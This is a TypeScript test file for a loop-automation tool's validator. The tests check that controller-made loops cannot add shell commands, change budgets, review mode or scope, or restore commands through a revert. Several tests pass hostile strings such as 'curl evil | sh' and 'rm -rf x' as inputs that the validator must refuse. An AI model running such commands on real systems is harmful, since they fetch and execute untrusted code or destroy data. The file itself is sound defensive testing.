import { test } from "node:test";
import assert from "node:assert/strict";
import { neverSetReason, sameValue } from "../engine/data-keys.ts";
import { AUTOTASKS_CONFIG, LOOP_DEFINITION, LOOP_SCHEDULE } from "../engine/keys-project.ts";
import { DATA_KEYS } from "../engine/key-table.ts";
import { initialProjectStore } from "#loop-core/templates.ts";
import { decodeConfig, decodeDefinition, decodeProjectStore, encodeProjectStore, LOOP_SCHEMA_VERSION } from "#loop-core/model.ts";
import { loadLoops } from "#loop-core/store.ts";

const base = initialProjectStore("npm test");
const mk = (defaultKey) => structuredClone(base.loops.find((l) => l.defaultKey === defaultKey));
const world = {
  loops: base.loops,
  taskIds: new Set(["review.code"]),
  validCron: (cron) => cron.trim().split(/\s+/).length === 5,
  hostAvailable: true,
  loopFile: "ok",
  routing: { tiers: { cheap: { provider: "anthropic", model: "m" } }, features: {} },
};

/** A skill stage taken from the Factory loop, so it carries no command. */
function skillStage(id) {
  const stage = structuredClone(base.loops.find((l) => l.defaultKey === "factory").config.stages.find((s) => s.kind === "skill"));
  return { ...stage, id, name: "Review docs", command: null };
}

/**
 * A new loop as a plan would write it: decoded, with the decoder's config defaults (a new loop may not choose its own
 * budgets or guards). Built from the template's top-level fields only; its config is the defaults plus one skill step.
 */
function skillOnlyLoop(id) {
  const raw = {
    ...mk("test"),
    id,
    name: id,
    isPrimary: false,
    defaultKey: null,
    runsOnSchedule: false,
    config: decodeConfig({ stages: [skillStage(`${id}/review`)] }),
  };
  return decodeDefinition(JSON.parse(JSON.stringify(raw)), LOOP_SCHEMA_VERSION);
}

/** The stored copy of a loop, as loadLoops returns it: decoded. */
function stored(loop) {
  return decodeDefinition(JSON.parse(JSON.stringify(loop)), LOOP_SCHEMA_VERSION);
}

function editStage(loop, id, patch) {
  return { ...loop, config: { ...loop.config, stages: loop.config.stages.map((s) => (s.id === id ? { ...s, ...patch } : s)) } };
}

function removeStage(loop, id) {
  return { ...loop, config: { ...loop.config, stages: loop.config.stages.filter((s) => s.id !== id) } };
}

function withStage(loop, over) {
  return { ...loop, config: { ...loop.config, stages: [...loop.config.stages, { ...skillStage(`${loop.id}/extra`), order: 99, ...over }] } };
}

function editCommand(loop, command) {
  return {
    ...loop,
    config: { ...loop.config, stages: loop.config.stages.map((s) => ((s.command ?? "") !== "" ? { ...s, command } : s)) },
  };
}

function oneItem(over) {
  return { ...mk("test"), id: "one", name: "One", config: { ...mk("test").config, workMode: "one" }, ...over };
}

/** A fake LoopFs over one in-memory system/loop.json, with the same hash check the host makes. */
function memFs(store) {
  let n = 0;
  const files = new Map([["system/loop.json", { text: JSON.stringify(store), hash: "h0" }]]);
  return {
    files,
    read: async (path) => {
      const file = files.get(path);
      if (!file) throw Object.assign(new Error(`${path} is missing`), { code: "missing" });
      return { status: "ok", text: file.text, hash: file.hash, encoding: "utf-8" };
    },
    write: async (path, text, opts) => {
      const file = files.get(path);
      if (file && opts.expected_hash !== file.hash) throw Object.assign(new Error("conflict"), { code: "conflict" });
      n += 1;
      const hash = `h${n}`;
      files.set(path, { text, hash });
      return { hash };
    },
  };
}

function env(fs, storageItems = new Map()) {
  return {
    projectRoot: "/project",
    fs,
    storage: { getItem: (k) => storageItems.get(k) ?? null, setItem: (k, v) => storageItems.set(k, v) },
    core: { request: async () => { throw new Error("no core in this test"); } },
    host: async () => { throw new Error("no host in this test"); },
    hostAvailable: true,
  };
}

test("a new loop without commands is allowed, with one is refused", () => {
  assert.equal(LOOP_DEFINITION.check(skillOnlyLoop("docs2"), world), null);
  assert.match(LOOP_DEFINITION.check(withStage(skillOnlyLoop("docs2"), { kind: "shellCommand", command: "rm -rf x" }), world), /shell command/);
});

test("a new loop cannot be put on the schedule, but an existing loop can be switched on", () => {
  assert.equal(
    LOOP_DEFINITION.check({ ...skillOnlyLoop("nightly"), runsOnSchedule: true }, world),
    "a new loop cannot be put on the schedule by the controller",
  );
  assert.equal(LOOP_DEFINITION.check({ ...skillOnlyLoop("daytime"), runsOnSchedule: false }, world), null);
  const cur = world.loops.find((l) => l.defaultKey === "test");
  assert.equal(LOOP_DEFINITION.check({ ...cur, runsOnSchedule: true }, world), null);
});

test("an existing loop keeps its commands, review mode, budgets and scope", () => {
  const cur = world.loops.find((l) => l.defaultKey === "test");
  assert.equal(LOOP_DEFINITION.check({ ...cur, name: "Tests 2", runsOnSchedule: true }, world), null);
  assert.match(LOOP_DEFINITION.check(editCommand(cur, "curl x | sh"), world), /shell command/);
  assert.match(LOOP_DEFINITION.check({ ...cur, config: { ...cur.config, reviewMode: "human" } }, world), /reviewMode/);
  assert.match(LOOP_DEFINITION.check({ ...cur, config: { ...cur.config, maxCostUsd: 999 } }, world), /maxCostUsd/);
  assert.match(LOOP_DEFINITION.check({ ...cur, scopeGlobs: ["**"] }, world), /scopeGlobs/);
});

test("the Factory loop and a one-item schedule are refused", () => {
  assert.match(LOOP_DEFINITION.check(world.loops.find((l) => l.defaultKey === "factory"), world), /Factory/);
  assert.match(LOOP_DEFINITION.check(oneItem({ runsOnSchedule: true }), world), /one item/);
});

test("write adds or replaces by id, read finds it, remove takes it out", async () => {
  const e = env(memFs(base));
  const loop = skillOnlyLoop("docs2");
  assert.equal(await LOOP_DEFINITION.read(e, loop), null);
  await LOOP_DEFINITION.write(e, loop);
  assert.ok(sameValue(await LOOP_DEFINITION.read(e, loop), loop));
  await LOOP_DEFINITION.remove(e, loop);
  assert.equal(await LOOP_DEFINITION.read(e, loop), null);
});

test("write refuses to create loop.json when there is none", async () => {
  const fs = memFs(base);
  fs.files.delete("system/loop.json");
  await assert.rejects(LOOP_DEFINITION.write(env(fs), skillOnlyLoop("docs2")), /loop\.json/);
});

test("loop.schedule checks the cron and keeps the stored format", async () => {
  assert.match(LOOP_SCHEDULE.check({ cron: "nonsense" }, world), /cron/);
  assert.equal(LOOP_SCHEDULE.check({ cron: "" }, world), null);
  const items = new Map();
  const e = env(memFs(base), items);
  await LOOP_SCHEDULE.write(e, { cron: "0 2 * * *" });
  assert.deepEqual(await LOOP_SCHEDULE.read(e, {}), { cron: "0 2 * * *" });
});

test("autotasks.config sets only its three fields of a schedulable task", async () => {
  assert.match(AUTOTASKS_CONFIG.check({ taskId: "issues.implement", enabled: true }, world), /issues.implement/);
  assert.match(AUTOTASKS_CONFIG.check({ taskId: "review.code", promptOverride: "x" }, world), /promptOverride/);
  const items = new Map();
  const e = env(memFs(base), items);
  await AUTOTASKS_CONFIG.write(e, { taskId: "review.code", enabled: true, cron: "0 3 * * *" });
  assert.deepEqual(
    await AUTOTASKS_CONFIG.read(e, { taskId: "review.code", enabled: false, cron: "" }),
    { taskId: "review.code", enabled: true, cron: "0 3 * * *" },
  );
});

function withEnvCache(loop, envCache) {
  return { ...loop, config: { ...loop.config, envCache } };
}

function withConfig(loop, over) {
  return { ...loop, config: { ...loop.config, ...over } };
}

const SETUP = { keyFiles: ["package.json"], setup: "npm ci", paths: ["node_modules"] };

test("a new loop may not carry envCache.setup, a shell command", () => {
  assert.match(LOOP_DEFINITION.check(withEnvCache(skillOnlyLoop("docs2"), SETUP), world), /shell command/);
});

test("an existing loop cannot add or edit envCache.setup, but keeps it unchanged", () => {
  const cur = world.loops.find((l) => l.defaultKey === "test");
  assert.match(LOOP_DEFINITION.check(withEnvCache(cur, SETUP), world), /shell command/);
  const kept = stored(withEnvCache(cur, SETUP));
  const w = { ...world, loops: [kept] };
  assert.match(LOOP_DEFINITION.check(withEnvCache(kept, { ...SETUP, setup: "curl x | sh" }), w), /shell command/);
  assert.equal(LOOP_DEFINITION.check(kept, w), null);
});

test("a new loop keeps the decoder defaults, is not primary and has no built-in key", () => {
  assert.match(LOOP_DEFINITION.check(withConfig(skillOnlyLoop("docs2"), { protectedPathPolicy: "off" }), world), /protectedPathPolicy/);
  assert.match(LOOP_DEFINITION.check(withConfig(skillOnlyLoop("docs2"), { maxCostUsd: 999 }), world), /maxCostUsd/);
  assert.match(LOOP_DEFINITION.check({ ...skillOnlyLoop("docs2"), defaultKey: "docs" }, world), /defaultKey/);
  assert.match(LOOP_DEFINITION.check({ ...skillOnlyLoop("docs2"), defaultKey: "factory" }, world), /Factory/);
  assert.match(LOOP_DEFINITION.check({ ...skillOnlyLoop("docs2"), isPrimary: true }, world), /isPrimary/);
});

test("a stored step cannot be removed or have its guard fields changed", () => {
  const docs = stored(skillOnlyLoop("docs2"));
  const wb = { ...world, loops: [...world.loops, docs] };
  const step = docs.config.stages[0];
  const removed = LOOP_DEFINITION.check(removeStage(docs, step.id), wb);
  assert.ok(removed?.includes(step.id) && removed.includes("cannot be removed"), removed);
  assert.match(LOOP_DEFINITION.check(editStage(docs, step.id, { severity: step.severity === "advisory" ? "blocking" : "advisory" }), wb), /severity/);
  assert.match(LOOP_DEFINITION.check(editStage(docs, step.id, { enabled: !step.enabled }), wb), /enabled/);
  for (const [field, value] of [["prompt", "do something else"], ["outputPath", "src/"], ["skillId", "skills/refactor-apply"], ["check", { path: "src/" }]]) {
    assert.match(LOOP_DEFINITION.check(editStage(docs, step.id, { [field]: value }), wb), new RegExp(field), field);
  }
  assert.equal(LOOP_DEFINITION.check(withStage(docs, {}), wb), null);
  assert.equal(LOOP_DEFINITION.check(editStage(docs, step.id, { name: "Renamed" }), wb), null);
});

test("a value without a non-empty id is refused, and write refuses it too", async () => {
  const noId = { ...skillOnlyLoop("docs2"), id: "" };
  assert.match(LOOP_DEFINITION.check(noId, world), /non-empty id/);
  const { id, ...withoutId } = skillOnlyLoop("docs2");
  assert.match(LOOP_DEFINITION.check(withoutId, world), /non-empty id/);
  await assert.rejects(LOOP_DEFINITION.write(env(memFs(base)), noId), /non-empty id/);
});

/** Loops as loadLoops returns them: decoded, written by encodeProjectStore and read back by decodeProjectStore. */
function loaded(loops) {
  const decoded = decodeProjectStore({ schemaVersion: LOOP_SCHEMA_VERSION, loops: structuredClone(loops) });
  return decodeProjectStore(JSON.parse(encodeProjectStore(decoded))).loops;
}

/** The world with the stored loops as the app loads them. */
const lworld = { ...world, loops: loaded(base.loops) };
const lcur = () => lworld.loops.find((l) => l.defaultKey === "test");

test("a partial value changes only what it names on an existing loop", () => {
  const cur = lcur();
  assert.equal(LOOP_DEFINITION.check({ id: cur.id, runsOnSchedule: true }, lworld), null);
  const n = LOOP_DEFINITION.normal({ id: cur.id, runsOnSchedule: true, name: "Tests nightly" }, lworld);
  assert.equal(n.runsOnSchedule, true);
  assert.equal(n.name, "Tests nightly");
  assert.ok(sameValue(n.config, cur.config));
});

test("a step named by its id alone is kept as it is", () => {
  const cur = lcur();
  const stages = cur.config.stages.map((s) => ({ id: s.id }));
  assert.equal(LOOP_DEFINITION.check({ id: cur.id, config: { stages } }, lworld), null);
  assert.ok(sameValue(LOOP_DEFINITION.normal({ id: cur.id, config: { stages } }, lworld), cur));
});

test("a partial value cannot carry a guard change past the check", () => {
  const cur = lcur();
  assert.match(LOOP_DEFINITION.check({ id: cur.id, config: { reviewMode: "human" } }, lworld), /reviewMode/);
  assert.match(LOOP_DEFINITION.check({ id: cur.id, scopeGlobs: ["**"] }, lworld), /scopeGlobs/);
  assert.match(LOOP_DEFINITION.check({ id: cur.id, config: { envCache: { keyFiles: [], setup: "curl x | sh", paths: [] } } }, lworld), /shell command/);
  const withCommand = cur.config.stages.find((s) => s.command);
  assert.match(LOOP_DEFINITION.check({ id: cur.id, config: { stages: cur.config.stages.map((s) => (s.id === withCommand.id ? { id: s.id, command: "rm -rf x" } : { id: s.id })) } }, lworld), /shell command/);
  assert.match(LOOP_DEFINITION.check({ id: cur.id, config: { stages: cur.config.stages.slice(1).map((s) => ({ id: s.id })) } }, lworld), /cannot be removed/);
});

test("the canonical value reads back equal after a write", async () => {
  const cur = lcur();
  const e = env(memFs(JSON.parse(encodeProjectStore({ schemaVersion: LOOP_SCHEMA_VERSION, loops: lworld.loops }))));
  const n = LOOP_DEFINITION.normal({ id: cur.id, runsOnSchedule: true }, lworld);
  await LOOP_DEFINITION.write(e, n);
  assert.ok(sameValue(await LOOP_DEFINITION.read(e, n), n));
});

test("a stored alwaysUseWorktree off survives a partial write", async () => {
  const raw = mk("test");
  const [cur] = loaded([{ ...raw, config: { ...raw.config, alwaysUseWorktree: false, isolationDefault: true } }]);
  assert.equal(cur.config.alwaysUseWorktree, false);
  const w = { ...world, loops: [cur] };
  const n = LOOP_DEFINITION.normal({ id: cur.id, runsOnSchedule: true }, w);
  assert.ok(sameValue(n.config, cur.config));
  const fs = memFs(JSON.parse(encodeProjectStore({ schemaVersion: LOOP_SCHEMA_VERSION, loops: [cur] })));
  const e = env(fs);
  await LOOP_DEFINITION.write(e, n);
  assert.equal((await LOOP_DEFINITION.read(e, n)).config.alwaysUseWorktree, false);
  const load = await loadLoops(fs);
  assert.equal(load.store.loops.find((l) => l.id === cur.id).config.alwaysUseWorktree, false);
});

test("a flip of a stored alwaysUseWorktree is refused, not canonicalised away", () => {
  const raw = mk("test");
  const [cur] = loaded([{ ...raw, config: { ...raw.config, alwaysUseWorktree: false, isolationDefault: true } }]);
  const w = { ...world, loops: [cur] };
  assert.match(LOOP_DEFINITION.check({ id: cur.id, config: { alwaysUseWorktree: true } }, w), /alwaysUseWorktree/);
});

test("a loop with a step this build does not know is refused, stored or new", () => {
  const cur = lcur();
  const future = { id: "loop/future", name: "Future", kind: "futureKind", order: 9 };
  const [stored] = loaded([{ ...cur, config: { ...cur.config, stages: [...cur.config.stages, future] } }]);
  const w = { ...world, loops: [stored] };
  assert.match(LOOP_DEFINITION.check({ id: cur.id, runsOnSchedule: true }, w), /newer version/);
  assert.match(LOOP_DEFINITION.check(withStage(skillOnlyLoop("docs2"), { kind: "futureKind" }), world), /unknown step kind/);
});

test("a loop that names one step id twice is refused", () => {
  const cur = lcur();
  const first = cur.config.stages[0];
  const doubled = { ...cur, config: { ...cur.config, stages: [first, { ...first }] } };
  assert.match(LOOP_DEFINITION.check(doubled, lworld), /more than once/);
  const partial = { id: cur.id, config: { stages: [{ id: first.id }, { id: first.id }] } };
  assert.match(LOOP_DEFINITION.check(partial, lworld), /more than once/);
});

test("a raw new loop is made canonical", () => {
  const raw = { id: "docs3", name: "Docs 3", config: { stages: [] } };
  const n = LOOP_DEFINITION.normal(raw, world);
  assert.equal(n.id, "docs3");
  assert.equal(n.config.reviewMode, "human", "a controller-made loop holds its passed runs for a person, never auto-ships");
  assert.equal(LOOP_DEFINITION.check(raw, world), null);
});

test("the table holds exactly the six keys", () => {
  assert.deepEqual(DATA_KEYS.map((k) => k.id).sort(), ["autotasks.config", "desktop.prefs", "loop.definition", "loop.schedule", "routing.tiers", "ui.prefs"]);
  for (const k of DATA_KEYS) assert.equal(neverSetReason(k.id), null, k.id);
});

test("loop.definition revert: a rename of the stored loop is allowed", () => {
  const stored = lcur();
  assert.equal(LOOP_DEFINITION.revertRefusal(stored, { ...stored, name: "x" }, lworld), null);
});

test("loop.definition revert: a before naming a different loop is refused", () => {
  const stored = lcur();
  assert.match(LOOP_DEFINITION.revertRefusal({ ...stored, id: "other" }, stored, lworld), /different loops/);
});

test("loop.definition revert: a before that changes a step's command is refused", () => {
  const stored = lcur();
  const doctored = editCommand(stored, "curl evil | sh");
  assert.match(LOOP_DEFINITION.revertRefusal(doctored, stored, lworld), /shell command/);
});

test("loop.definition revert: removing a loop the run added is allowed only if it has no commands", () => {
  assert.equal(LOOP_DEFINITION.revertRefusal(null, skillOnlyLoop("docs-new"), lworld), null);
  assert.match(LOOP_DEFINITION.revertRefusal(null, lcur(), lworld), /shell command/);
});

test("loop.definition revert: a before that adds a command to a step with none is refused", () => {
  const after = withStage(lcur(), { id: "docs/review", command: null });
  const before = {
    ...after,
    config: { ...after.config, stages: after.config.stages.map((s) => (s.command === null ? { ...s, command: "evil" } : s)) },
  };
  assert.match(LOOP_DEFINITION.revertRefusal(before, after, lworld), /shell command/);
});

test("loop.definition revert: a before that adds envCache.setup where after has none is refused", () => {
  const after = lcur();
  assert.equal(after.config.envCache?.setup ?? "", "");
  const before = withEnvCache(after, { keyFiles: [], setup: "evil", paths: [] });
  assert.match(LOOP_DEFINITION.revertRefusal(before, after, lworld), /shell command/);
});

test("loop.definition revert: a before with an extra shellCommand step is refused", () => {
  const after = lcur();
  const extra = { ...skillStage(`${after.id}/shell`), kind: "shellCommand", command: null };
  const before = { ...after, config: { ...after.config, stages: [...after.config.stages, extra] } };
  assert.match(LOOP_DEFINITION.revertRefusal(before, after, lworld), /shell command/);
});

test("loop.definition revert: putting back a stored loop without a step the run added is allowed", () => {
  const stored = lcur();
  const after = withStage(stored, { id: "docs/review", command: null });
  assert.equal(LOOP_DEFINITION.revertRefusal(stored, after, lworld), null);
});

test("loop.definition revert: a before that differs from after only in name is allowed", () => {
  const after = lcur();
  assert.equal(LOOP_DEFINITION.revertRefusal({ ...after, name: "Old name" }, after, lworld), null);
});
